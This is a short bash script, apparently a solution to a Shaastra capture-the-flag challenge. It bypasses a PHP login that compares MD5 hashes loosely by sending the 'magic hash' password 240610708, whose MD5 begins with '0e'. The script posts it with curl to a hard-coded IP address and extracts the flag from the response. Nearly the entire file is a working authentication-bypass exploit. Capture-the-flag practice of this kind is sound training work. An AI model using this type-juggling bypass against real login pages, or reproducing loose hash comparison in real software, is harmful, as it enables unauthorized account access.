#!/usr/bin/env bash
# Authorized CTF challenge: PHP loose comparison on MD5 magic hash.
# Password 240610708 has md5 0e462097431906509019562988736854 (a "0e" magic hash).
curl -sS -X POST http://34.100.195.217:8084/ --data "password=240610708" | grep -o "Shaastra{[^}]*}"
